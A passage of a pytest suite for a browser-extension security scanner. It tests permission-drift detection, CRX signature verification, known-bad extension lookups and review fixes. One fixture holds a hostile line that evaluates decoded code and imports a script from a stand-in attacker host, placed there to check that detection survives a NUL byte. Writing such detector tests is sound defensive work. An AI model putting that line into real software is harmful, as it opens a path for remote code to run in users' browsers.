    assert diff["permissions_added"] == [{"name": "<all_urls>", "optional": False},
                                         {"name": "cookies", "optional": False}, {"name": "history", "optional": True}]
    assert diff["permissions_removed"] == [{"name": "tabs", "optional": False}]
    assert diff["content_sites_added"] == ["https://bank.example/*"]
    assert diff["hosts_added"] == ["collect.example.net"]
    assert [s["id"] for s in diff["signals_added"]] == ["code-eval"]
    warns = browserext.change_warnings(diff, "Example helper")
    assert len(warns) == 1 and "cookies" in warns[0] and "1.1.0 adds since 1.0.0" in warns[0]


def test_an_update_that_only_removes_is_not_drift(tmp_path):
    diff = versions(tmp_path, {**MV3, "permissions": ["storage", "tabs"]}, {**MV3, "version": "1.1.0"})
    assert not diff["drift"] and diff["permissions_removed"]
    assert browserext.change_warnings(diff, "x") == []


def test_a_new_update_address_is_drift_and_an_author_change_is_a_warning(tmp_path):
    diff = versions(tmp_path, {**MV3, "author": "Alice"},
                    {**MV3, "update_url": "https://updates.example.net/crx", "author": "Mallory"})
    assert diff["drift"] and set(diff["changed"]) == {"update_url", "author"}
    warns = browserext.change_warnings(diff, "x")
    assert any("update address" in w for w in warns) and any("author from Alice to Mallory" in w for w in warns)
    diff = versions(tmp_path / "2", {**MV3, "author": "Alice"}, {**MV3, "author": "Mallory"})
    assert not diff["drift"]


def test_a_signal_seen_more_often_is_reported(tmp_path):
    diff = versions(tmp_path, MV3, MV3, {"a__js": "eval(1)"}, {"a__js": "eval(1)\neval(2)\neval(3)"})
    assert diff["signals_grew"] == [{"id": "code-eval", "title": browserext.CODE_SIGNALS["code-eval"][1],
                                     "from": 1, "to": 3}]


def test_comparing_two_different_extensions_is_said(tmp_path):
    o = {**browserext.analyse(write_ext(tmp_path / "o", MV3)), "id": ID_A}
    n = {**browserext.analyse(write_ext(tmp_path / "n", MV3)), "id": ID_B}
    diff = browserext.compare(o, n)
    assert not diff["same_extension"] and "different extension" in browserext.change_warnings(diff, "x")[0]


def test_compare_and_the_drift_gate_end_to_end(tmp_path):
    old = tmp_path / "old.crx"
    old.write_bytes(crx({"manifest.json": json.dumps(MV3)}))
    new = write_ext(tmp_path / "new", {**MV3, "version": "1.1.0", "permissions": ["storage", "debugger"]})
    assert run(tmp_path, "--path", str(new), "--compare-with", str(old), "--fail-on", "permission-drift",
               "--scanners", "trivy,osv") == cli.EXIT_THRESHOLD
    a = assessment(tmp_path)
    assert a["browser_extensions"]["changes"]["permissions_added"] == [{"name": "debugger", "optional": False}]
    assert "hosts_all" not in a["browser_extensions"]["extensions"][0]
    md = (tmp_path / "out" / "summary.md").read_text(encoding="utf-8")
    assert "asks for more than the older version" in md
    # Found running the test kit (23 Nov): the warning named the new version twice.
    (adds,) = [w for w in a["warnings"] if "adds since" in w]
    assert adds.startswith("Example helper (no ID) 1.1.0 adds since 1.0.0: permissions debugger")
    same = write_ext(tmp_path / "same", {**MV3, "version": "1.1.0"})
    assert run(tmp_path, "--path", str(same), "--compare-with", str(old), "--fail-on",
               "permission-drift") == cli.EXIT_OK


@pytest.mark.parametrize("which, words", [
    ("profile", "not a profile or a folder of extensions"),
    ("old-not-ext", "not a browser extension"),
    ("no-compare", "--fail-on permission-drift needs --compare-with"),
])
def test_compare_misuse_is_a_usage_error(tmp_path, capsys, which, words):
    prof = profile(tmp_path, {ID_A: MV3})
    one = write_ext(tmp_path / "one", MV3)
    args = {"profile": ["--path", str(prof), "--compare-with", str(one)],
            "old-not-ext": ["--path", str(one), "--compare-with", str(tmp_path / "Default" / "Preferences")],
            "no-compare": ["--path", str(one), "--fail-on", "permission-drift"]}[which]
    assert run(tmp_path, *args) == cli.EXIT_USAGE
    assert words in capsys.readouterr().err


def test_the_drift_gate_is_not_evaluated_without_a_comparison():
    class Args:
        no_exploits = False
        browser_info = {"extensions": []}

    gaps = gates.not_evaluated(["permission-drift"], {"status": "ok"}, None, Args())
    assert gaps == [("permission-drift", "the two versions were not compared")]


# ------------------------------------------------------------------------------------------- the shipped list

def test_the_shipped_known_bad_extensions():
    data = integrity._bundled_known_bad()
    entries = data["browser_extensions"]
    assert integrity._valid_known_bad(data) and len({e["id"] for e in entries}) == len(entries) >= 19
    assert all(r.strip().startswith("https://") for e in entries for r in e["reference"].split(","))
    assert integrity.known_bad_extension("pajkjnmeojmbapicmbpliphjmcekeaac", "24.10.4")
    assert integrity.known_bad_extension("pajkjnmeojmbapicmbpliphjmcekeaac", "24.10.5") is None
    assert integrity.known_bad_extension("eokjikchkppnkdipbiggnmlkahcdkikp", "1.0")  # every version


# ------------------------------------------------------------------------------------------- the CRX signature (PR 3)

@pytest.fixture(scope="module")
def signer_keys():
    pytest.importorskip("cryptography")
    from .crxsigner import rsa_key

    return {"dev": rsa_key(), "store": rsa_key()}


def signed_crx(tmp_path, keys, manifest=MV3, store=True, name="signed.crx") -> Path:
    from .crxsigner import sign, zip_of

    f = tmp_path / name
    f.write_bytes(sign(zip_of({"manifest.json": json.dumps(manifest)}), keys["dev"],
                       [keys["store"]] if store else []))
    return f


@pytest.fixture
def test_store(monkeypatch, signer_keys):
    from oss_intake import crxsign

    from .crxsigner import spki

    monkeypatch.setattr(crxsign, "STORE_KEY_SHA256", hashlib.sha256(spki(signer_keys["store"])).digest())


def test_a_store_signed_crx_end_to_end(tmp_path, signer_keys, test_store):
    from .crxsigner import id_of

    assert run(tmp_path, "--path", str(signed_crx(tmp_path, signer_keys))) == cli.EXIT_OK
    a = assessment(tmp_path)
    info = a["browser_extensions"]
    assert info["signature"]["status"] == "verified" and info["signature"]["store"]
    assert info["extensions"][0]["id"] == id_of(signer_keys["dev"])  # the ID comes from the signed header
    assert not any("CRX" in w or "Chrome Web Store" in w for w in a["warnings"])
    assert "CRX signature: verified" in (tmp_path / "out" / "summary.md").read_text(encoding="utf-8")


def test_a_developer_signed_crx_is_a_warning(tmp_path, signer_keys, test_store):
    assert run(tmp_path, "--path", str(signed_crx(tmp_path, signer_keys, store=False))) == cli.EXIT_OK
    assert any("not by the Chrome Web Store" in w for w in assessment(tmp_path)["warnings"])


def test_a_changed_crx_leads_the_report(tmp_path, signer_keys, test_store):
    from .crxsigner import zip_of

    f = signed_crx(tmp_path, signer_keys)
    data = f.read_bytes()
    end = 12 + struct.unpack("<I", data[8:12])[0]
    # The signed header of the real file over another, valid zip: a swapped payload.
    f.write_bytes(data[:end] + zip_of({"manifest.json": json.dumps({**MV3, "permissions": ["debugger"]})}))
    assert run(tmp_path, "--path", str(f)) == cli.EXIT_OK
    w = assessment(tmp_path)["warnings"]
    assert w[0].startswith("CRX SIGNATURE DOES NOT MATCH") and "changed after it was signed" in w[0]


def test_a_crx_on_the_known_bad_list_is_found_by_its_signed_id(tmp_path, signer_keys, test_store, monkeypatch):
    from .crxsigner import id_of

    real = integrity._bundled_known_bad
    bad_id = id_of(signer_keys["dev"])

    def listed():
        data = real()
        data["browser_extensions"] = [{"id": bad_id, "name": "n", "versions": ["1.0.0"], "reference": "https://r",
                                       "note": "a test entry"}]
        return data
    monkeypatch.setattr(integrity, "_bundled_known_bad", listed)
    monkeypatch.setattr(integrity, "_published", None)
    assert run(tmp_path, "--path", str(signed_crx(tmp_path, signer_keys)), "--fail-on", "malicious",
               "--scanners", "trivy,osv") == cli.EXIT_THRESHOLD


def test_without_the_extra_a_crx_is_not_checked_and_says_so(tmp_path, signer_keys, monkeypatch):
    from oss_intake import crxsign

    monkeypatch.setattr(crxsign, "_crypto", lambda: None)
    assert run(tmp_path, "--path", str(signed_crx(tmp_path, signer_keys))) == cli.EXIT_OK
    a = assessment(tmp_path)
    assert a["browser_extensions"]["signature"]["status"] == "not_checked"
    assert any("CRX signature of" in w and "signatures extra" in w for w in a["warnings"])


def test_no_release_date_warning_for_extensions(tmp_path):
    """Agreed 23 Nov: a profile or an extension has no single release, so the release-lag warning is noise."""
    prof = profile(tmp_path, {ID_A: MV3})
    assert run(tmp_path, "--path", str(prof)) == cli.EXIT_OK
    assert not any("No release date known" in w for w in assessment(tmp_path)["warnings"])


def test_a_shipped_node_modules_folder_is_noted_beside_its_findings(tmp_path):
    from oss_intake.models import Finding

    folder = write_ext(tmp_path / "Default" / "Extensions" / ID_A / "1.0.0_0", MV3)
    (folder / "node_modules" / "minimist").mkdir(parents=True)
    (folder / "node_modules" / "minimist" / "package.json").write_text('{"name": "minimist", "version": "1.2.5"}',
                                                                      encoding="utf-8")
    info = browserext.assess(tmp_path / "Default")
    assert info["extensions"][0]["node_modules"]
    browserext.attribute(info, [Finding(vuln_id="CVE-2099-0001", package="minimist", installed="1.2.5",
                                        severity="CRITICAL",
                                        target=f"Extensions/{ID_A}/1.0.0_0/node_modules/minimist/package.json")])
    _, blocks = report.browser_section({"browser_extensions": info})
    assert "ships a node_modules folder" in json.dumps(blocks)


# ------------------------------------------------------------------------------------------- the review (23 Nov)

def test_review_crx_id_comes_from_the_signature_not_the_manifest_key(tmp_path, signer_keys, test_store, monkeypatch):
    """Review 1: the browser installs a .crx under its signer's ID and replaces the manifest's key; a manifest key
    naming a harmless extension must not hide a known-bad signer."""
    from .crxsigner import id_of

    bad_id = id_of(signer_keys["dev"])
    harmless_key = base64.b64encode(b"a harmless extension's public key").decode()
    real = integrity._bundled_known_bad()
    real["browser_extensions"] = [{"id": bad_id, "name": "n", "versions": ["*"], "reference": "https://r",
                                   "note": "test"}]
    monkeypatch.setattr(integrity, "_bundled_known_bad", lambda: json.loads(json.dumps(real)))
    monkeypatch.setattr(integrity, "_published", None)
    f = signed_crx(tmp_path, signer_keys, manifest={**MV3, "key": harmless_key})
    assert run(tmp_path, "--path", str(f), "--fail-on", "malicious", "--scanners", "trivy,osv") == cli.EXIT_THRESHOLD
    (e,) = assessment(tmp_path)["browser_extensions"]["extensions"]
    assert e["id"] == bad_id and any(s["id"] == "identity" for s in e["signals"])


def test_review_unverified_crx_is_looked_up_under_both_ids(tmp_path, signer_keys, monkeypatch):
    from oss_intake import crxsign

    from .crxsigner import id_of

    monkeypatch.setattr(crxsign, "_crypto", lambda: None)
    bad_id = id_of(signer_keys["dev"])
    real = integrity._bundled_known_bad()
    real["browser_extensions"] = [{"id": bad_id, "name": "n", "versions": ["*"], "reference": "https://r",
                                   "note": "test"}]
    monkeypatch.setattr(integrity, "_bundled_known_bad", lambda: json.loads(json.dumps(real)))
    monkeypatch.setattr(integrity, "_published", None)
    f = signed_crx(tmp_path, signer_keys, manifest={**MV3, "key": base64.b64encode(b"other").decode()})
    assert run(tmp_path, "--path", str(f), "--fail-on", "malicious", "--scanners", "trivy,osv") == cli.EXIT_THRESHOLD


def test_review_a_dot_named_crx_is_still_assessed(tmp_path, listed):
    """Review 2: .ext.crx unpacked to a folder named .ext, which the staged read skipped: no extension, no gate."""
    f = tmp_path / ".ext.crx"
    f.write_bytes(crx({"manifest.json": json.dumps({**MV3, "name": "Dotted"})}))
    assert run(tmp_path, "--path", str(f)) == cli.EXIT_OK
    assert [e["name"] for e in assessment(tmp_path)["browser_extensions"]["extensions"]] == ["Dotted"]


def test_review_drift_sees_content_sites_past_the_first_200(tmp_path):
    """Review 3: the content-script sites were cut to 200 before comparing, so a site added after them was missed."""
    many = [f"*://a{i:03d}.example.com/*" for i in range(200)]
    old = {**MV3, "content_scripts": [{"matches": many, "js": ["c.js"]}]}
    new = {**MV3, "content_scripts": [{"matches": [*many, "https://*.bank.example/*"], "js": ["c.js"]}]}
    diff = versions(tmp_path, old, new)
    assert diff["content_sites_added"] == ["https://*.bank.example/*"] and diff["drift"]


def test_review_a_nul_byte_does_not_hide_code(tmp_path):
    """Review 4: one NUL in the first 8 KB made a script count as binary, so it was not read."""
    found = code(tmp_path, bg__js="/*\0*/ eval(atob(x)); importScripts('https://evil.example.com/x.js');")
    assert {"code-eval", "code-import-remote"} <= set(found)


def test_review_a_script_the_manifest_names_is_read_whatever_its_name(tmp_path):
    folder = write_ext(tmp_path / "e", {**MV3, "content_scripts": [{"matches": ["<all_urls>"], "js": ["c.map"]}]})
    (folder / "c.map").write_text("eval(1)", encoding="utf-8")
    e = browserext.analyse(folder)
    assert any(s["id"] == "code-eval" for s in e["signals"])


def test_review_files_read_counts_only_files_read(tmp_path):
    folder = write_ext(tmp_path / "e", MV3)
    (folder / "x.js.map").write_text("{}", encoding="utf-8")
    (folder / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 4)
    assert browserext.analyse(folder)["code_facts"]["files_read"] == 0


def test_review_hosts_are_linear_on_a_hostile_file(tmp_path):
    """Review 6: each URL was checked against a list of up to 1,000 hosts. Compared with a baseline, not a fixed
    time (the Windows runners are slow)."""
    import time

    many = " ".join(f"https://h{i}.example.com" for i in range(1000))
    hostile = write_ext(tmp_path / "a", MV3, x__js="")
    (hostile / "x.js").write_text(many + " https://h999.example.com" * 60000, encoding="utf-8")
    plain = write_ext(tmp_path / "b", MV3, x__js="")
    (plain / "x.js").write_text("https://h0.example.com " * (len(many) // 23 + 60000), encoding="utf-8")
    t0 = time.perf_counter()
    browserext.analyse(plain)
    base = time.perf_counter() - t0
    t0 = time.perf_counter()
    browserext.analyse(hostile)
    assert time.perf_counter() - t0 < base * 3 + 0.2


def test_review_manifests_chrome_reads_with_raw_newlines_and_x_escapes():
    """Chromium reads manifests with JSON_PARSE_CHROMIUM_EXTENSIONS (comments, \\r and \\n inside strings, \\xNN
    escapes): a manifest using them must not be unreadable here, or it hides from the checks."""
    raw = b'{"name": "line one\nline two", "version": "1.0", "description": "\\x41BC", "manifest_version": 3}'
    data = browserext.parse_manifest(raw)
    assert data is not None and data["name"] == "line one\nline two" and data["description"] == "ABC"


@pytest.mark.parametrize("pattern", ["https://*:*/*", "*://*:8080/*", "http://*:443/"])
def test_review_every_site_patterns_with_a_port(pattern):
    assert browserext.is_all_sites(pattern)


def test_review_remote_scripts_in_other_script_directives():
    for directive in ("script-src-elem", "worker-src"):
        found = signals({**MV3, "manifest_version": 2,
                         "content_security_policy": f"script-src 'self'; {directive} https://cdn.example.net"})
        assert "csp-remote" in found, directive


# ------------------------------------------------------------------------------------------- blocked folders (8 Dec)


def _blocked(monkeypatch, folder: Path) -> None:
    """Reading folder's entries is refused, as macOS refuses another app's data without Full Disk Access."""
    real = Path.iterdir

    def iterdir(self):
        if self == folder:
            raise PermissionError(1, "Operation not permitted", str(self))
        return real(self)
    monkeypatch.setattr(Path, "iterdir", iterdir)


def test_a_profile_that_cannot_be_read_is_not_reported_as_empty(tmp_path, monkeypatch, capsys):
    """Found on a Mac (8 Dec): macOS refused to list Chrome's Extensions folder, and oss-intake said no extensions
    were installed. A folder it cannot read must say so, not look empty."""
    prof = profile(tmp_path, {ID_A: MV3})
    monkeypatch.setattr(browserext, "profile_dir", lambda name: prof)
    _blocked(monkeypatch, prof / "Extensions")
    assert run(tmp_path, "--browser", "chrome") == cli.EXIT_USAGE
    err = capsys.readouterr().err
    assert "could not be read: permission denied" in err and "no extensions are installed" not in err


def test_a_path_that_cannot_be_read_says_so(tmp_path, monkeypatch, capsys):
    prof = profile(tmp_path, {ID_A: MV3})
    _blocked(monkeypatch, prof / "Extensions")
    assert run(tmp_path, "--path", str(prof)) == cli.EXIT_USAGE
    assert "could not be read: permission denied" in capsys.readouterr().err
